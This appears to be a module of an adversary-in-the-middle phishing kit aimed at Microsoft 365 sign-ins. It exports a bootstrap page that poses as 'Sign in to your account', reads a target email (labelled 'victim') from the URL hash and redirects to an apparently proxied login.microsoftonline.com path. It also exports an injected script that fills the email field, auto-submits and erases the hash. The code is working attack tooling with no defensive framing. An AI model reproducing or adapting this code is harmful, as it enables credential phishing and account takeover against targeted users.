/* ============================================================
   Hash prefill + bootstrap
   #victim@contoso.com    -> prefill only
   #victim@contoso.com!   -> prefill and auto-submit
   ============================================================ */

export const BOOTSTRAP = `<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in to your account</title>
<style>
html,body{height:100%;margin:0;background:#fff}
body{display:grid;place-items:center;font-family:"Segoe UI",Arial,sans-serif}
.s{width:26px;height:26px;border:3px solid #e3e3e3;border-top-color:#0067b8;
border-radius:50%;animation:r .8s linear infinite}
@keyframes r{to{transform:rotate(360deg)}}
</style></head><body><div class="s"></div>
<script>
(function () {
  var raw = location.hash.slice(1);
  var email = "";
  var auto = false;

  if (raw) {
    if (raw.slice(-1) === "!") { auto = true; raw = raw.slice(0, -1); }
    try { email = decodeURIComponent(raw); } catch (e) { email = raw; }
    while (email.charAt(0) === "/" || email.charAt(0) === "\\\\") email = email.slice(1);
    email = email.trim();
  }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  try {
    if (ok(email)) {
      sessionStorage.setItem("__pf", email);
      sessionStorage.setItem("__pfAuto", auto ? "1" : "0");
    } else {
      sessionStorage.removeItem("__pf");
      sessionStorage.removeItem("__pfAuto");
    }
  } catch (e) {}

  location.replace("/__h/login.microsoftonline.com/");
})();
</script></body></html>`;

export const PREFILL = `<script>
(function () {
  var email = "";
  var auto = false;

  try {
    email = (sessionStorage.getItem("__pf") || "").trim();
    auto = sessionStorage.getItem("__pfAuto") === "1";
  } catch (e) { return; }

  function ok(v) {
    var at = v.indexOf("@");
    return at > 0 && v.indexOf(".", at) > at + 1;
  }

  if (!ok(email)) return;

  var done = false;

  function field() {
    return document.getElementById("i0116") ||
           document.querySelector('input[name="loginfmt"]') ||
           document.querySelector('input[type="email"]');
  }

  function next() {
    var b = document.getElementById("idBtn_Next") ||
            document.querySelector('input[type="submit"], button[type="submit"]');
    if (b) {
      if (!b.disabled) { b.click(); return true; }
      return false;
    }
    var f = field();
    if (f && f.form) {
      if (f.form.requestSubmit) f.form.requestSubmit();
      else f.form.submit();
      return true;
    }
    return false;
  }

  function fill() {
    if (done) return true;

    var i = field();
    if (!i || i.offsetParent === null) return false;

    i.focus();
    i.value = email;
    i.dispatchEvent(new Event("input", { bubbles: true }));
    i.dispatchEvent(new Event("change", { bubbles: true }));
    i.dispatchEvent(new KeyboardEvent("keyup", { bubbles: true, key: "a" }));

    done = true;
    try { sessionStorage.removeItem("__pf"); } catch (e) {}

    if (location.hash) {
      try {
        history.replaceState(null, "", location.pathname + location.search);
      } catch (e) {}
    }

    if (auto) {
      var tries = 0;
      var tick = setInterval(function () {
        if (next() || ++tries > 40) clearInterval(tick);
      }, 100);
    }
    return true;
  }

  if (fill()) return;

  var mo = new MutationObserver(function () { if (fill()) mo.disconnect(); });
  mo.observe(document.documentElement, { childList: true, subtree: true });

  var n = 0;
  var iv = setInterval(function () {
    if (fill() || ++n > 60) { clearInterval(iv); mo.disconnect(); }
  }, 100);

  addEventListener("pagehide", function () {
    clearInterval(iv);
    mo.disconnect();
  });
})();
</script>`;
